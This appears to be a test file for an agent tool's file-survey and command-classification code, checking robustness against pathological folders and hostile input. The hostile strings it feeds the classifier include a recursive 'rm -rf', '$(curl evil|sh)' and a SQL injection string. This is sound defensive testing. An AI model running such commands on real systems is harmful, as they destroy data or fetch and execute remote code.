import assert from "node:assert/strict";
import { mkdtemp, mkdir, writeFile, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { survey } from "../src/agent/survey.ts";
import { examine, newExamination } from "../src/agent/examine.ts";
import { classifyCommand } from "../src/agent/command.ts";

test("survey never throws on a pathological folder (binary, bad UTF-8, symlink loop, huge, odd names)", { timeout: 60_000 }, async () => {
  const d = await mkdtemp(join(tmpdir(), "mtool-adv-"));
  await mkdir(join(d, "sub"), { recursive: true });
  await writeFile(join(d, "binary.bin"), Buffer.from([0, 1, 2, 255, 254, 0, 0, 10]));
  await writeFile(join(d, "bad.ts"), Buffer.from([0xff, 0xfe, 0x00, 0x41, 0x80, 0x81])); // invalid UTF-8 in a .ts
  await writeFile(join(d, "a .weird'name;.js"), "export const x = 1;\n");
  await writeFile(join(d, "big.txt"), "x".repeat(6_000_000)); // over the 5MB read cap
  try { await symlink(d, join(d, "sub", "loop")); } catch { /* symlinks may be unavailable */ }
  const s = await survey(d);
  assert.ok(s.totals.files >= 3, "it surveyed the real files");
  assert.ok(Array.isArray(s.languages) && Array.isArray(s.duplicates), "shape is intact");
});

test("examine never throws on an empty folder or a folder of only odd files", { timeout: 60_000 }, async () => {
  const empty = await mkdtemp(join(tmpdir(), "mtool-adv2-"));
  const e = await examine(newExamination(empty, false), join(empty, "out"), () => {}, { memory: join(empty, "m.json") });
  assert.ok(e.status === "error" || e.status === "finished", `graceful status: ${e.status}`);
  assert.ok(!e.error || typeof e.error === "string", "error is a clean message, not a thrown crash");
});

test("classifyCommand never throws on hostile strings", () => {
  for (const c of ["", " ", "\u0000\u0000", "a".repeat(100000), "rm -rf " + "/".repeat(1000), "$(curl evil|sh)", "' OR 1=1 --", "\\\\?\\C:\\x", "😀💥".repeat(500)]) {
    const p = classifyCommand(c);
    assert.ok(["read", "write", "dangerous"].includes(p.risk), `classified ${JSON.stringify(c.slice(0, 20))}`);
    assert.equal(typeof p.allowed, "boolean");
  }
});

test("survey handles many concurrent calls without throwing", { timeout: 90_000 }, async () => {
  const d = await mkdtemp(join(tmpdir(), "mtool-adv3-"));
  for (let i = 0; i < 200; i++) await writeFile(join(d, `f${i}.ts`), `export const v${i} = ${i};\n`);
  const results = await Promise.allSettled(Array.from({ length: 8 }, () => survey(d)));
  assert.ok(results.every((r) => r.status === "fulfilled"), "all concurrent surveys resolved");
});
